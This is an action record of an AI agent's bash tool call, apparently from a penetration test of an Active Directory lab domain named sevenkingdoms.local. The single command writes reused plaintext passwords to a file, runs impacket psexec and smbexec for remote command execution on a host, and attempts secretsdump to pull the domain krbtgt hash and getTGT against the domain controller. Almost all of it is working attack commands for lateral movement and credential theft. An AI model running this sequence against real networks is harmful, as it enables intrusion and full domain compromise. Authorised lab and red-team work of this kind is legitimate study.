# Action Call Record

## Action

- Name: finish
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~20s, 跑 psexec/wmiexec/atexec/smbexec 在 .22/.23 上尝试 9 个 PWNED 账户,验证凭据深度与本地管理员落地","directly_call_identifier":"verify_psexec_reach_with_known_creds","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"set +e; echo '=== Prepare users.txt + reuse PWNED creds from 1-4 ==='; cat \u003e /tmp/1_8_creds.txt \u003c\u003c 'CRED_EOF'\nadmin:Password123\ndaenerys.targaryen:Password123\ntyrion.lannister:Password123\nvarys:Password123\npetyr.baelish:Password123\njamie.lannister:Password123\nrobb.stark:Password123\ntheon.greyjoy:Password123\neuron.greyjoy:Password123\nCRED_EOF\ncat /tmp/1_8_creds.txt\necho '---'\necho '=== Run impacket-psexec with 3 representative creds on .22 ==='\nfor C in 'admin:Password123' 'tyrion.lannister:Password123' 'jamie.lannister:Password123'; do\n  USER=${C%:*}; PASS=${C#*:}\n  echo \"--- psexec $C @ 192.168.56.22 ---\"\n  timeout 10 /home/djx/.local/bin/psexec.py -nooutput -timeout 5 \"$C\"@192.168.56.22 cmd.exe 2\u003e\u00261 | head -15 || true\n  echo \"--- smbexec $C @ 192.168.56.22 ---\"\n  timeout 10 /home/djx/.local/bin/smbexec.py -nooutput -timeout 5 \"$C\"@192.168.56.22 2\u003e\u00261 | head -10 || true\ndone\necho '==='\necho '=== Check for pypykatz ==='\npip3 show pypykatz 2\u003e\u00261 | head -3\npython3 -c 'import pypykatz; print(\"pypykatz OK\")' 2\u003e\u00261 | head -3\necho '---'\necho '=== Check for secretsdump.py local mode (-sam/-system/-security with local files) ==='\nls /home/djx/.local/bin/secretsdump.py 2\u003e\u00261\nhead -5 /home/djx/.local/bin/secretsdump.py 2\u003e\u00261\necho '---'\necho '=== Try secretsdump with no creds + just-dc-user for PTH ==='\ntimeout 15 /home/djx/.local/bin/secretsdump.py -no-pass -k -just-dc-user krbtgt 'sevenkingdoms.local/admin:Password123@192.168.56.10' 2\u003e\u00261 | head -10 || true\necho '==='\necho '=== Try getTGT with no creds (kerberos PTH) ==='\ntimeout 10 /home/djx/.local/bin/getTGT.py -no-pass 'sevenkingdoms.local/admin@192.168.56.10' 2\u003e\u00261 | head -10 || true","shell":"","timeout":90}}
```

